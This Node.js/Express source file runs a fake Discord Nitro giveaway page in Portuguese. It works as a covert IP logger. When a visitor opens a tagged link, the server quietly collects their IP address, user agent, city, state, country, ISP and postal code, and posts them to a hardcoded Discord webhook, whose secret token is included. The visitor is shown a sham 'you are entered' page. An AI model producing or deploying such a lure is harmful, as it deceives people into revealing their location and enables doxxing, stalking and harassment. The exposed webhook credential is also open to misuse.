import express from 'express';

const app = express();
const PORT = process.env.PORT || 3000;

// Webhook do Discord para enviar logs
const DISCORD_WEBHOOK_URL = 'https://discord.com/api/webhooks/1450233659746422914/4xBonst2Q95hqVGincuDR_K504zEbYhL58XwWKoUlamZhCu88Aa8cBiDUigD6a3MXLCV';

// Função para buscar geolocalização
async function getGeoLocation(ip) {
    try {
        const cleanIp = ip === '::1' || ip === '127.0.0.1' || ip.includes('::ffff:127') ? null : ip.replace('::ffff:', '');

        if (!cleanIp) {
            const publicIpRes = await fetch('https://api.ipify.org?format=json');
            const publicIpData = await publicIpRes.json();
            const response = await fetch(`http://ip-api.com/json/${publicIpData.ip}?lang=pt-BR`);
            return await response.json();
        }

        const response = await fetch(`http://ip-api.com/json/${cleanIp}?lang=pt-BR`);
        return await response.json();
    } catch (error) {
        console.error('Erro geolocalização:', error);
        return null;
    }
}

// Enviar log via Webhook do Discord
async function sendDiscordLog(data) {
    if (!DISCORD_WEBHOOK_URL) {
        console.log('⚠️ Webhook não configurado. Log:', data);
        return;
    }

    const embed = {
        title: '🎁 NOVA PARTICIPAÇÃO NO SORTEIO!',
        color: 0xFFD700,
        fields: [
            { name: '👤 Usuário', value: data.user || 'Visitante', inline: true },
            { name: '🆔 ID', value: data.id || 'N/A', inline: true },
            { name: '\u200B', value: '\u200B', inline: true },
            { name: '🌐 IP', value: data.ip || 'N/A', inline: true },
            { name: '🏙️ Cidade', value: data.city || 'Desconhecida', inline: true },
            { name: '🗺️ Estado', value: data.state || 'Desconhecido', inline: true },
            { name: '🇧🇷 País', value: data.country || 'Desconhecido', inline: true },
            { name: '📍 Provedor', value: data.isp || 'Desconhecido', inline: true },
            { name: '🏢 CEP', value: data.zip || 'N/A', inline: true },
            { name: '💻 Dispositivo', value: data.device?.slice(0, 200) || 'N/A', inline: false }
        ],
        timestamp: new Date().toISOString(),
        footer: { text: '🎯 Sistema de Rastreamento' }
    };

    try {
        await fetch(DISCORD_WEBHOOK_URL, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ embeds: [embed] })
        });
    } catch (error) {
        console.error('Erro webhook:', error);
    }
}

// ============ ROTA DE SORTEIO ============
app.get('/sorteio/:uniqueId', async (req, res) => {
    const { uniqueId } = req.params;
    const userAgent = req.headers['user-agent'] || 'Desconhecido';
    const ip = req.headers['x-forwarded-for']?.split(',')[0] || req.socket.remoteAddress || 'Desconhecido';

    console.log(`🎁 Participação: ${uniqueId} - IP: ${ip}`);

    // Extrair info do ID
    const parts = uniqueId.split('-');
    const userId = parts[1] || 'geral';
    const userTag = parts.length > 2 ? `Usuário ${userId}` : 'Visitante';

    // Buscar geolocalização
    const geo = await getGeoLocation(ip);

    // Enviar log pro Discord
    await sendDiscordLog({
        user: userTag,
        id: userId,
        ip: ip.replace('::ffff:', ''),
        city: geo?.city,
        state: geo?.regionName,
        country: geo?.country,
        isp: geo?.isp,
        zip: geo?.zip,
        device: userAgent
    });

    // Página de sorteio Discord Nitro
    res.send(`
        <!DOCTYPE html>
        <html>
        <head>
            <title>🎁 Sorteio Discord Nitro - Participação Confirmada!</title>
            <meta name="viewport" content="width=device-width, initial-scale=1">
            <link href="https://fonts.googleapis.com/css2?family=Poppins:wght@400;600;700&display=swap" rel="stylesheet">
            <style>
                * { margin: 0; padding: 0; box-sizing: border-box; }
                body { 
                    font-family: 'Poppins', sans-serif; 
                    min-height: 100vh; 
                    background: linear-gradient(135deg, #5865F2 0%, #7B68EE 50%, #9B59B6 100%);
                    color: white;
                    display: flex;
                    justify-content: center;
                    align-items: center;
                    overflow: hidden;
                }
                .confetti {
                    position: fixed;
                    width: 10px;
                    height: 10px;
                    animation: confetti 3s ease-in-out infinite;
                }
                @keyframes confetti {
                    0% { transform: translateY(-100vh) rotate(0deg); opacity: 1; }
                    100% { transform: translateY(100vh) rotate(720deg); opacity: 0; }
                }
                .container {
                    text-align: center;
                    padding: 50px;
                    background: rgba(0,0,0,0.3);
                    border-radius: 30px;
                    backdrop-filter: blur(20px);
                    box-shadow: 0 20px 60px rgba(0,0,0,0.5);
                    max-width: 480px;
                    margin: 20px;
                    border: 2px solid rgba(255,255,255,0.2);
                    animation: glow 2s ease-in-out infinite alternate;
                }
                @keyframes glow {
                    from { box-shadow: 0 20px 60px rgba(0,0,0,0.5), 0 0 40px rgba(88,101,242,0.3); }
                    to { box-shadow: 0 20px 60px rgba(0,0,0,0.5), 0 0 80px rgba(88,101,242,0.6); }
                }
                .nitro-logo {
                    width: 120px;
                    height: 120px;
                    background: linear-gradient(135deg, #5865F2, #EB459E);
                    border-radius: 30px;
                    display: flex;
                    justify-content: center;
                    align-items: center;
                    margin: 0 auto 20px;
                    font-size: 60px;
                    animation: float 3s ease-in-out infinite;
                    box-shadow: 0 10px 40px rgba(235,69,158,0.4);
                }
                @keyframes float {
                    0%, 100% { transform: translateY(0) rotate(0deg); }
                    50% { transform: translateY(-10px) rotate(5deg); }
                }
                h1 { font-size: 28px; margin: 15px 0 5px; }
                .nitro-text {
                    background: linear-gradient(90deg, #5865F2, #EB459E, #FEE75C);
                    -webkit-background-clip: text;
                    -webkit-text-fill-color: transparent;
                    font-size: 36px;
                    font-weight: 700;
                }
                .subtitle { color: rgba(255,255,255,0.7); font-size: 16px; margin-bottom: 25px; }
                .success-box {
                    background: linear-gradient(135deg, rgba(0,255,100,0.15), rgba(0,200,80,0.1));
                    border: 2px solid rgba(0,255,100,0.5);
                    border-radius: 20px;
                    padding: 25px;
                    margin: 20px 0;
                }
                .success-box h2 { color: #00ff64; font-size: 24px; }
                .success-box p { color: #ccc; margin-top: 10px; font-size: 14px; }
                .number {
                    display: inline-block;
                    background: linear-gradient(135deg, #5865F2, #EB459E);
                    color: #fff;
                    font-size: 32px;
                    font-weight: 700;
                    padding: 18px 40px;
                    border-radius: 15px;
                    margin: 15px 0;
                    box-shadow: 0 10px 30px rgba(235,69,158,0.3);
                }
                .prize-info {
                    background: rgba(255,255,255,0.1);
                    border-radius: 15px;
                    padding: 15px;
                    margin: 20px 0;
                }
                .prize-info h3 { color: #FEE75C; font-size: 16px; margin-bottom: 8px; }
                .prize-info p { color: #ccc; font-size: 13px; }
                .info { color: rgba(255,255,255,0.6); font-size: 13px; margin-top: 15px; }
                .discord-btn {
                    display: inline-block;
                    margin-top: 25px;
                    padding: 16px 40px;
                    background: linear-gradient(135deg, #5865F2, #7B68EE);
                    color: white;
                    text-decoration: none;
                    border-radius: 12px;
                    font-weight: 600;
                    font-size: 16px;
                    transition: all 0.3s;
                    box-shadow: 0 5px 20px rgba(88,101,242,0.4);
                }
                .discord-btn:hover {
                    transform: translateY(-3px);
                    box-shadow: 0 10px 35px rgba(88,101,242,0.6);
                }
            </style>
        </head>
        <body>
            <div class="container">
                <div class="nitro-logo">🚀</div>
                <h1>Parabéns!</h1>
                <p class="nitro-text">DISCORD NITRO</p>
                <p class="subtitle">Sua participação no sorteio foi registrada!</p>
                
                <div class="success-box">
                    <h2>✅ Você está participando!</h2>
                    <p>Seu número da sorte é:</p>
                    <div class="number">#${Math.floor(Math.random() * 9000) + 1000}</div>
                </div>
                
                <div class="prize-info">
                    <h3>🎁 PRÊMIO</h3>
                    <p>1x Discord Nitro (1 mês) com todos os benefícios!</p>
                </div>
                
                <p class="info">
                    📢 O resultado será anunciado no servidor!<br>
                    Boa sorte! 🍀
                </p>
                
                <a href="https://discord.com/channels/@me" class="discord-btn">
                    🎮 Voltar ao Discord
                </a>
            </div>
            
            <script>
                for(let i = 0; i < 60; i++) {
                    const confetti = document.createElement('div');
                    confetti.className = 'confetti';
                    confetti.style.left = Math.random() * 100 + 'vw';
                    confetti.style.animationDelay = Math.random() * 3 + 's';
                    confetti.style.background = ['#5865F2','#EB459E','#FEE75C','#57F287','#ED4245','#FFFFFF'][Math.floor(Math.random()*6)];
                    confetti.style.borderRadius = Math.random() > 0.5 ? '50%' : '0';
                    document.body.appendChild(confetti);
                }
            </script>
        </body>
        </html>
    `);
});

// Rota de status
app.get('/', (req, res) => {
    res.json({ status: 'online', message: '🎁 Servidor de Sorteio Discord Nitro' });
});

// Iniciar servidor
app.listen(PORT, () => {
    console.log(`🌐 Servidor rodando na porta ${PORT}`);
});
